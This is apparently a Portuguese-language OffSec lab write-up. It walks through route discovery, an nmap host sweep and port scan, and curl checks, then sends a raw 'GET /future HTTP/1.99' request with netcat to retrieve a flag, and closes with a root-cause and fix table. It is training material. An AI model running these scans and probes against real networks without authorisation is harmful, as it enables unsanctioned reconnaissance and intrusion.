---
tags:
  - offsec
  - web
  - http
  - protocol-version
alvo: 192.168.200.10
servico: HTTP na porta 80
cve: não aplicável
nivel: iniciante
status: concluído
data: 2026-07-24
flag: OS{Welcome_to_the_future}
---

# Target 1 — versão HTTP incomum em `/future`

Este registro documenta a investigação real feita a partir da máquina atacante
`cyberia`, conectada à VPN Universal. O objetivo era acessar `/future`, alterar a
versão do protocolo para `HTTP/1.99` e recuperar a flag.

## Índice

- [Como pensar](#como-pensar)
- [Pré-requisitos e contexto](#pré-requisitos-e-contexto)
- [Fase 1 — identificar a rede do laboratório](#fase-1--identificar-a-rede-do-laboratório)
- [Fase 2 — localizar a máquina ativa](#fase-2--localizar-a-máquina-ativa)
- [Fase 3 — validar o serviço e o endpoint](#fase-3--validar-o-serviço-e-o-endpoint)
- [Fase 4 — enviar HTTP 1.99](#fase-4--enviar-http-199)
- [Reprodução visual no Burp Suite](#reprodução-visual-no-burp-suite)
- [Troubleshooting](#troubleshooting)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Cadeia de exploração](#cadeia-de-exploração)
- [Checklist — o que sempre observar](#checklist--o-que-sempre-observar)
- [Glossário](#glossário)
- [Auditoria do documento](#auditoria-do-documento)

## Como pensar

Uma requisição HTTP começa com uma linha como:

```text
GET /future HTTP/1.1
```

Ela informa método, caminho e versão do protocolo. Normalmente o cliente envia
`HTTP/1.1`; neste exercício, a versão é também uma entrada processada pela
aplicação. A ideia é mudar somente esse campo e observar se a resposta muda.

```text
VPN ativa
   ↓
descobrir a rede roteada
   ↓
localizar o alvo que responde
   ↓
confirmar porta 80 e /future
   ↓
GET /future HTTP/1.99
   ↓
OS{Welcome_to_the_future}
```

Analogia: a versão HTTP funciona como a edição de um idioma declarada no começo
de uma carta. Um servidor robusto aceita apenas edições previstas ou rejeita as
demais. Aqui, declarar uma “edição do futuro” aciona deliberadamente a resposta
secreta.

## Pré-requisitos e contexto

| Item | Valor real usado | Finalidade |
|---|---|---|
| Máquina | Kali Linux da sessão `cyberia` | Origem dos testes |
| VPN | Universal, interface `tun0` | Acesso à rede OffSec |
| IP VPN do atacante | `192.168.45.221` | Endereço recebido na VPN |
| Rede do laboratório | `192.168.200.0/24` | Faixa roteada pela VPN |
| Alvo descoberto | `192.168.200.10` | Servidor do exercício |
| `iproute2` | versão instalada no sistema | Consultar rotas |
| Nmap | 7.99 | Descoberta de host e portas |
| curl | versão instalada no sistema | Validar HTTP convencional |
| Netcat (`nc`) | versão instalada no sistema | Enviar uma requisição HTTP bruta |
| Burp Suite | alternativa visual, não usada na execução | Editar a linha da requisição |

Todos os comandos das fases seguintes foram executados no shell local da
máquina atacante, com diretório de trabalho `/home/cyberia`.

## Fase 1 — identificar a rede do laboratório

### Observação e hipótese

A VPN havia criado `tun0`, mas o endereço da máquina-alvo ainda não era
conhecido. A pergunta ofensiva foi: “qual rede remota está sendo encaminhada
pela VPN?”. A hipótese era que uma rota por `tun0` revelaria a faixa do lab.

**Objetivo:** usar `ip` para consultar a tabela de roteamento do atacante.

```bash
ip route
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ip` | Consulta e administra objetos de rede do Linux | Mostra a visão de rede real do atacante |
| `route` | Seleciona a tabela de rotas | Revela quais redes usam a VPN |

### Saída obtida

```text
default via 192.168.15.1 dev wlan0 proto dhcp src 192.168.15.6 metric 600
192.168.15.0/24 dev wlan0 proto kernel scope link src 192.168.15.6 metric 600
192.168.45.0/24 dev tun0 proto kernel scope link src 192.168.45.221
192.168.98.0/24 dev vmnet8 proto kernel scope link src 192.168.98.1
192.168.149.0/24 dev vmnet1 proto kernel scope link src 192.168.149.1
192.168.200.0/24 via 192.168.45.254 dev tun0
```

### O que observar e decisão

A última linha é a evidência importante: tráfego destinado a
`192.168.200.0/24` segue pelo gateway `192.168.45.254` na interface `tun0`.
Resultado: a faixa relevante era `192.168.200.0/24`; o próximo teste deveria
localizar hosts ativos nela.

## Fase 2 — localizar a máquina ativa

### Observação, restrição e hipótese

Conhecíamos a rede, mas não o IP do Target 1. Um levantamento de disponibilidade
da faixa poderia separar infraestrutura da VPN de uma máquina-alvo recém-ativa.

**Objetivo:** usar Nmap em modo de descoberta de hosts, sem varrer portas nesta
etapa.

```bash
sudo -n nmap -sn -n 192.168.200.0/24 --min-rate 500
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `sudo -n` | Executa como administrador sem pedir senha interativa | Permite os métodos de descoberta do Nmap e falha rápido se não houver autorização |
| `nmap` | Descobre hosts e serviços de rede | Identifica os endereços acessíveis |
| `-sn` | Faz descoberta de host sem port scan | Nesta fase interessava apenas saber quem estava ativo |
| `-n` | Não resolve nomes por DNS | Evita atraso e mantém os IPs explícitos |
| `192.168.200.0/24` | Testa os 256 endereços da sub-rede | É a rede originada na Fase 1 |
| `--min-rate 500` | Solicita pelo menos 500 sondas por segundo | Acelera a pequena faixa autorizada do lab |

### Saída obtida

```text
Nmap scan report for 192.168.200.10
Host is up (0.15s latency).
Nmap scan report for 192.168.200.254
Host is up (0.14s latency).
```

### O que observar e decisão

Havia dois hosts. O `.254` coincide com o padrão de infraestrutura/gateway,
enquanto `192.168.200.10` era o candidato a Target 1. Isso ainda era uma
hipótese; o teste discriminante seguinte foi verificar portas web no `.10`.

## Fase 3 — validar o serviço e o endpoint

### 3.1 Portas web

**Objetivo:** usar Nmap para testar somente portas web comuns no candidato,
reduzindo o escopo e confirmando onde o servidor escuta.

```bash
sudo -n nmap -Pn -n -sT -p 80,443,3000,5000,8000,8080,8888,9000 192.168.200.10 --reason
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `sudo -n` | Executa sem prompt interativo de senha | Mantém o teste automatizável |
| `-Pn` | Trata o host como ativo | O host já havia sido confirmado na fase anterior |
| `-n` | Desativa DNS | Evita resolução desnecessária |
| `-sT` | Usa conexão TCP completa | Confirma a conectividade de forma direta |
| `-p 80,443,3000,5000,8000,8080,8888,9000` | Limita o scan às portas listadas | Testa portas web comuns sem varredura ampla |
| `192.168.200.10` | Define o alvo | IP originado na Fase 2 |
| `--reason` | Explica por que uma porta recebeu aquele estado | Ajuda a distinguir resposta de recusa |

### Saída obtida

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-24 15:27 -0300
Nmap scan report for 192.168.200.10
Host is up, received user-set (0.15s latency).

PORT     STATE  SERVICE        REASON
80/tcp   open   http           syn-ack
443/tcp  closed https          conn-refused
3000/tcp closed ppp            conn-refused
5000/tcp closed upnp           conn-refused
8000/tcp closed http-alt       conn-refused
8080/tcp closed http-proxy     conn-refused
8888/tcp closed sun-answerbook conn-refused
9000/tcp closed cslistener     conn-refused

Nmap done: 1 IP address (1 host up) scanned in 0.20 seconds
```

### O que observar e decisão

Somente `80/tcp` estava aberta. Portanto, o transporte correto era HTTP sem TLS,
em `http://192.168.200.10/`.

### 3.2 Teste HTTP convencional

**Objetivo:** usar curl para confirmar que `/future` existe antes de alterar a
versão do protocolo. Também foi testado HTTPS, que falhou porque a porta 443
estava fechada.

```bash
for u in http://192.168.200.10/ http://192.168.200.10/future https://192.168.200.10/future; do curl -k -sS -m 8 -o /dev/null -w "$u -> %{http_code} %{remote_ip}:%{remote_port}\n" "$u" || true; done
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `for u in ...; do ...; done` | Repete o teste para cada URL | Compara raiz, endpoint e HTTPS |
| `curl` | Realiza requisições HTTP/HTTPS | Valida o comportamento convencional |
| `-k` | Ignora validação de certificado TLS | Permite o probe HTTPS mesmo sem certificado confiável |
| `-sS` | Oculta progresso, mas mantém erros | Produz saída compacta sem esconder falhas |
| `-m 8` | Limita cada tentativa a oito segundos | Evita espera indefinida |
| `-o /dev/null` | Descarta o corpo | Nesta etapa interessavam status, IP e porta |
| `-w "..."` | Imprime campos de diagnóstico | Expõe código, IP remoto e porta |
| `"$u"` | Usa, entre aspas, a URL da iteração | Evita interpretação indesejada pelo shell |
| `|| true` | Continua o laço mesmo se curl falhar | Permite registrar a falha HTTPS e prosseguir |
| `;` | Separa comandos no laço | Define a sequência da construção do shell |

### Saída obtida

```text
http://192.168.200.10/ -> 404 192.168.200.10:80
http://192.168.200.10/future -> 200 192.168.200.10:80
curl: (7) Failed to connect to 192.168.200.10 port 443 after 147 ms: Could not connect to server
https://192.168.200.10/future -> 000 :-1
```

### O que observar e decisão

A raiz retornou `404`, mas `/future` retornou `200` na porta 80. O fracasso em
443 não era defeito da VPN: confirmava a recusa já vista no Nmap. Com método,
caminho e transporte confirmados, restava mudar exclusivamente a versão HTTP.

## Fase 4 — enviar HTTP 1.99

### Como a requisição foi montada

O shell local gera bytes com `printf`; o pipe entrega esses bytes ao Netcat; o
Netcat abre uma conexão TCP com a porta 80; então o servidor web interpreta a
linha `GET /future HTTP/1.99`. Não há shell ou comando executado no alvo: o
conteúdo transportado é somente uma requisição HTTP.

**Objetivo:** usar Netcat porque ele permite controlar literalmente a versão na
linha inicial, algo que clientes HTTP de alto nível podem normalizar ou rejeitar.

```bash
timeout 15 sh -c "printf 'GET /future HTTP/1.99\r\nHost: 192.168.200.10\r\nConnection: close\r\n\r\n' | nc -v 192.168.200.10 80" | tee /tmp/future-http-1.99-response.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `timeout 15` | Encerra o comando após 15 segundos | Evita bloqueio se o servidor mantiver a conexão |
| `sh -c "..."` | Pede ao shell que interprete a sequência entre aspas | Agrupa geração e envio da requisição sob o timeout |
| `printf '...'` | Emite exatamente o texto e os escapes informados | Cria a mensagem HTTP bruta |
| `GET` | Método HTTP de leitura | Solicita o recurso sem corpo |
| `/future` | Caminho do recurso | Endpoint validado na fase anterior |
| `HTTP/1.99` | Versão declarada na request line | É a alteração exigida pelo exercício |
| `\r\n` | CRLF, terminador de linha do HTTP/1.x | Separa request line e cabeçalhos |
| `Host: 192.168.200.10` | Cabeçalho de host virtual | Identifica o host solicitado |
| `Connection: close` | Solicita fechamento após a resposta | Faz o Netcat terminar previsivelmente |
| `\r\n\r\n` | Linha vazia após os cabeçalhos | Marca o fim da requisição |
| Primeiro `\|` | Liga a saída do `printf` à entrada do `nc` | Transporta a requisição bruta |
| `nc -v 192.168.200.10 80` | Conecta de modo verboso ao alvo na porta 80 | Envia os bytes sem normalizar HTTP/1.99 |
| Segundo `\|` | Liga toda a resposta ao `tee` | Permite exibir e registrar a evidência |
| `tee /tmp/future-http-1.99-response.txt` | Mostra a resposta e cria uma cópia local | Preserva a saída real da sessão |

### Saída obtida

```http
192.168.200.10: inverse host lookup failed: Unknown host
(UNKNOWN) [192.168.200.10] 80 (http) open
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 90
Server: Werkzeug/2.0.1 Python/3.7.10
Date: Fri, 24 Jul 2026 18:28:02 GMT

<html><body><title>Flag</title><h1>Flag</h1><p>OS{Welcome_to_the_future}</p></body></html>
```

### Interpretação

O aviso de resolução reversa não impediu a conexão: a linha seguinte confirma
`80 (http) open`. O servidor respondeu `200 OK` e colocou no corpo:

```text
OS{Welcome_to_the_future}
```

É normal a resposta declarar `HTTP/1.0`; o campo manipulado foi a versão da
requisição, não uma obrigação sobre a versão escolhida pelo servidor na resposta.

## Reprodução visual no Burp Suite

**Não executado nesta máquina — alternativa didática**

O teste real foi feito com Netcat, portanto não há captura ou saída do Burp a
atribuir a esta sessão. Para reproduzir visualmente:

1. Configure o navegador para usar o proxy `127.0.0.1:8080` do Burp.
2. Com **Proxy → Intercept** ligado, visite
   `http://192.168.200.10/future`.
3. Envie a requisição para **Repeater**.
4. No editor de mensagem, altere somente a request line:

```http
GET /future HTTP/1.99
Host: 192.168.200.10
Connection: close
```

5. Clique em **Send** e procure no corpo HTML pelo padrão `OS{...}`.

O método continua `GET`, o caminho continua `/future`, o host continua
`192.168.200.10` e não há cookie, token ou corpo. A única variável do teste deve
ser `HTTP/1.1` → `HTTP/1.99`. Se o Repeater normalizar ou recusar a versão, use o
Inspector para conferir a request line; se ainda assim não preservar os bytes,
o Netcat da Fase 4 é o teste discriminante apropriado.

### Árvore de troubleshooting no Burp

```text
Sem resposta?
├─ Connection refused → conferir VPN e porta 80
├─ Timeout → conferir rota para 192.168.200.0/24
├─ 404 → conferir exatamente o caminho /future
├─ 200 sem flag → confirmar que saiu HTTP/1.99, não HTTP/1.1
└─ Burp rejeita a versão → enviar a requisição bruta com nc
```

## Troubleshooting

| Sintoma real ou possível | Evidência/causa | Ação |
|---|---|---|
| HTTPS falhou | `Failed to connect ... port 443` e Nmap mostrou `closed` | Usar HTTP na porta 80 |
| Raiz retornou 404 | `/` não é o endpoint do desafio | Manter `/future`, que retornou 200 |
| “inverse host lookup failed” | Netcat não encontrou PTR para o IP | Ignorar; a conexão foi confirmada como aberta |
| Resposta declara HTTP/1.0 | Versão da resposta é decisão do servidor | Verificar a versão enviada na requisição |

## Causa-raiz e correção

| Comportamento | Causa-raiz | Impacto | Correção recomendada |
|---|---|---|---|
| Flag liberada para `HTTP/1.99` | A lógica da aplicação usa uma versão HTTP controlada pelo cliente como condição de autorização/segredo | Divulgação de informação | Nunca usar a versão do protocolo como controle de acesso; autenticar e autorizar no servidor |
| Versão não padrão chega à aplicação | A pilha aceita ou repassa uma versão incomum | Amplia estados de parsing testáveis | Aplicar lista de versões suportadas e retornar `505 HTTP Version Not Supported` às demais |

## Cadeia de exploração

```text
ip route
→ rede 192.168.200.0/24 via tun0
→ nmap -sn
→ candidato 192.168.200.10
→ porta 80 aberta
→ /future retorna 200
→ GET /future HTTP/1.99
→ OS{Welcome_to_the_future}
```

## Checklist — o que sempre observar

- [x] A rota do alvo realmente passa pela interface VPN.
- [x] O IP foi descoberto antes de ser usado.
- [x] A porta e o transporte foram confirmados.
- [x] O caminho foi validado com uma requisição convencional.
- [x] Apenas uma variável foi alterada: a versão HTTP.
- [x] CRLF e a linha vazia final foram enviados corretamente.
- [x] A resposta bruta foi preservada.
- [x] Falhas de DNS reverso foram separadas de falhas TCP.
- [x] A flag veio do corpo real da resposta.

## Glossário

| Termo | Explicação |
|---|---|
| HTTP | Protocolo de aplicação usado para requisições e respostas web |
| HTTP/1.x | Família textual do protocolo HTTP cuja primeira linha contém método, alvo e versão |
| Request line | Primeira linha da requisição HTTP |
| Header/cabeçalho | Metadado enviado depois da request line |
| CRLF | Sequência carriage return + line feed (`\r\n`) que termina linhas em HTTP/1.x |
| TCP | Protocolo de transporte orientado a conexão usado pelo HTTP deste lab |
| TLS | Camada criptográfica normalmente usada pelo HTTPS |
| HTTPS | HTTP transportado dentro de TLS |
| DNS | Sistema que associa nomes a endereços IP |
| PTR/DNS reverso | Registro que tenta associar um IP de volta a um nome |
| VPN | Túnel de rede que dá acesso à faixa isolada do laboratório |
| `tun0` | Interface virtual criada pela VPN nesta sessão |
| CIDR `/24` | Notação de rede com 24 bits de prefixo, equivalente à máscara 255.255.255.0 |
| Nmap | Ferramenta de descoberta de hosts e enumeração de portas |
| curl | Cliente de transferência usado para validar HTTP convencional |
| Netcat/`nc` | Utilitário que lê e escreve bytes em conexões de rede |
| Burp Suite | Proxy de interceptação e bancada de testes de requisições web |
| Proxy | Intermediário que recebe e encaminha tráfego |
| Repeater | Ferramenta do Burp para editar e reenviar requisições |
| Werkzeug | Biblioteca/servidor WSGI Python identificado no cabeçalho da resposta |
| WSGI | Interface padronizada entre servidores web e aplicações Python |

## Auditoria do documento

| Bloco | Item | Status | Ação tomada |
|---|---|---|---|
| A | A1 Frontmatter | ✅ | Campos obrigatórios presentes |
| A | A2 Índice | ✅ | Links para todas as fases principais |
| A | A3 Pré-requisitos | ✅ | Inseridos antes da Fase 1 |
| A | A4 Como pensar | ✅ | Fluxo e conceito incluídos |
| A | A5 Glossário | ✅ | Termos técnicos definidos |
| A | A6 Checklist | ✅ | Checklist final incluído |
| A | A7 Causa-raiz/correção | ✅ | Tabela incluída |
| B | B1 Decisões sem suporte | ✅ | Decisões seguem comandos e saídas |
| B | B2 Variáveis de shell | ✅ | IPs reais usados |
| B | B3 Saída truncada | ✅ | Nenhuma saída contém elipse de truncamento |
| B | B4 Tabelas de parâmetros | ✅ | Cada comando real tem tabela |
| B | B5 Caminhos sem origem | ✅ | Único arquivo é criado pelo `tee` no próprio comando |
| B | B6 Scripts externos | ✅ | Nenhum script externo usado |
| B | B7 Comandos destrutivos | ✅ | Nenhum comando destrutivo |
| B | B8 Fontes sem URL | ✅ | Nenhuma fonte externa usada |
| B | B9 Operadores | ✅ | Pipes, laço, aspas e encadeamento explicados |
| B | B10 Payload remoto | ✅ | Fluxo local → TCP → parser HTTP explicitado |
| B | B11 Callback | ✅ | Não houve callback/exfiltração |
| B | B12 Artefatos | ✅ | Evidência criada e caminho explicado |
| B | B13 Divergência de técnica | ✅ | HTTPS falhou; HTTP/1.99 concluiu |
| B | B14 Valores ambientais | ✅ | Rede, IP, porta e interface têm origem |
| C | C1/C2 Termos técnicos | ✅ | Acrônimos e ferramentas cobertos |
| D | D1 Linearidade | ✅ | Descoberta precede uso |
| D | D2 Flags em arquivo | ✅ | Flag veio na resposta HTTP, não em arquivo remoto |
| D | D3 Transporte | ✅ | Requisição completa precede interpretação |
| E | E1 Objetivo das ferramentas | ✅ | `ip`, Nmap, curl e Netcat introduzidos |
| E | E2 Ferramentas/pré-requisitos | ✅ | Tabela e corpo consistentes |
| F | F1 Leitor frio | ✅ | Máquina, diretório, intérprete e divergências descritos |
| F | F2 Reprodução sequencial | ✅ | Valores descobertos antes do uso |
| F | F3 Pensamento ofensivo | ✅ | Observação, hipótese, teste, resultado e decisão narrados |
| F | F4 Interpretação | ✅ | Camadas e escapes explicados |
| F | F5 Burp Suite | ✅ | Alternativa didática rotulada, sem saída fabricada |

